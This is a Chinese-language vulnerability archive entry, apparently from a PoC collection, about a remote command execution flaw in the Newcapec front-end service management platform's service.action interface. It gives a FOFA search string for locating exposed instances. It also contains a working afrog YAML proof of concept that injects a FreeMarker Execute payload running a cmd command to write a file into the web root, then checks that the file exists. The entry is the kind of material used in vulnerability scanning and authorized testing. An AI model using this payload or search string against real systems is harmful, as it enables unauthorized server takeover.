---
title: 'newcapec-service-action-rce: 新开普 前置服务管理平台 service.action 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 新开普 前置服务管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/newcapec-service-action-rce.yaml
biupoc_url: https://poc.biu.life/ti/lbzT6ROcfv5R1bm7HKAkTbl7czw4nBEfy2G7KsFqi8j1ShVZ1cq-ArzXiSXF3xTG4U5pE1js0mb6PBwgNUFbX01OCo28EcRw7yslklUYOCzX0BwSEzJ91OJoodMO4IQp7uJcoazq9EGvqUpiABwGEMPW1aKyIlBIIFb_
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%96%B0%E5%BC%80%E6%99%AE-%E5%89%8D%E7%BD%AE%E6%9C%8D%E5%8A%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-service.action-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/luck-ying/Library-POC/blob/master/2023HW/2023.8.15/%E6%96%B0%E5%BC%80%E6%99%AE%E5%89%8D%E7%BD%AE%E6%9C%8D%E5%8A%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0service.action%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.py
- https://cn-sec.com/archives/2247856.html
- https://github.com/admin772/POC/blob/main/%E6%96%B0%E5%BC%80%E6%99%AE%E6%8E%8C%E4%B8%8A%E6%A0%A1%E5%9B%AD%E6%9C%8D%E5%8A%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0/%E6%96%B0%E5%BC%80%E6%99%AE%E6%8E%8C%E4%B8%8A%E6%A0%A1%E5%9B%AD%E6%9C%8D%E5%8A%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0service.action%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://cn-sec.com/archives/2254476.html
- https://github.com/zh-byte/rce
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/newcapec-rce.yaml
- https://ddpoc.com/DVB-2025-8842.html
- https://wlaq.sdws.edu.cn/2024/0117/c2095a55140/pagem.htm
- https://jiwo.org/ken/detail.php?id=3329
---

# newcapec-service-action-rce: 新开普 前置服务管理平台 service.action 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lbzT6ROcfv5R1bm7HKAkTbl7czw4nBEfy2G7KsFqi8j1ShVZ1cq-ArzXiSXF3xTG4U5pE1js0mb6PBwgNUFbX01OCo28EcRw7yslklUYOCzX0BwSEzJ91OJoodMO4IQp7uJcoazq9EGvqUpiABwGEMPW1aKyIlBIIFb_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：新开普 前置服务管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

新开普 前置服务管理平台 service.action 接口存在远程命令执行漏洞，攻击者通过漏洞可以获取服务器权限fofa: title="掌上校园服务管理平台"

## PoC

```yaml
id: newcapec-service-action-rce

info:
  name: 新开普 前置服务管理平台 service.action 远程命令执行漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    新开普 前置服务管理平台 service.action 接口存在远程命令执行漏洞，攻击者通过漏洞可以获取服务器权限
    fofa: title="掌上校园服务管理平台"
  tags: newcapec,rce
  created: 2023/09/05

set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(32)
rules:
  r0:
    request:
      method: POST
      path: /service_transport/service.action
      headers:
        Content-Type: application/json
      body: |
        {"command":"GetFZinfo","UnitCode":"<#assign ex = \"freemarker.template.utility.Execute\"?new()>${ex(\"cmd /c echo {{randbody}} > ./webapps/ROOT/{{randstr}}.txt\")}"}
    expression: response.status == 200 && response.body.bcontains(b'"_result":')
  r1:
    request:
      method: GET
      path: /{{randstr}}.txt
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_newcapec-service-action-rce-新开普-前置服务管理平台-service-action-远程命令执行漏洞.yaml`](../../pocs/2025/2025_newcapec-service-action-rce-新开普-前置服务管理平台-service-action-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/newcapec-service-action-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E6%96%B0%E5%BC%80%E6%99%AE-%E5%89%8D%E7%BD%AE%E6%9C%8D%E5%8A%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-service.action-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/luck-ying/Library-POC/blob/master/2023HW/2023.8.15/%E6%96%B0%E5%BC%80%E6%99%AE%E5%89%8D%E7%BD%AE%E6%9C%8D%E5%8A%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0service.action%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.py
- https://cn-sec.com/archives/2247856.html
- https://github.com/admin772/POC/blob/main/%E6%96%B0%E5%BC%80%E6%99%AE%E6%8E%8C%E4%B8%8A%E6%A0%A1%E5%9B%AD%E6%9C%8D%E5%8A%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0/%E6%96%B0%E5%BC%80%E6%99%AE%E6%8E%8C%E4%B8%8A%E6%A0%A1%E5%9B%AD%E6%9C%8D%E5%8A%A1%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0service.action%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.md
- https://cn-sec.com/archives/2254476.html
- https://github.com/zh-byte/rce
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/newcapec-rce.yaml
- https://ddpoc.com/DVB-2025-8842.html
- https://wlaq.sdws.edu.cn/2024/0117/c2095a55140/pagem.htm
- https://jiwo.org/ken/detail.php?id=3329
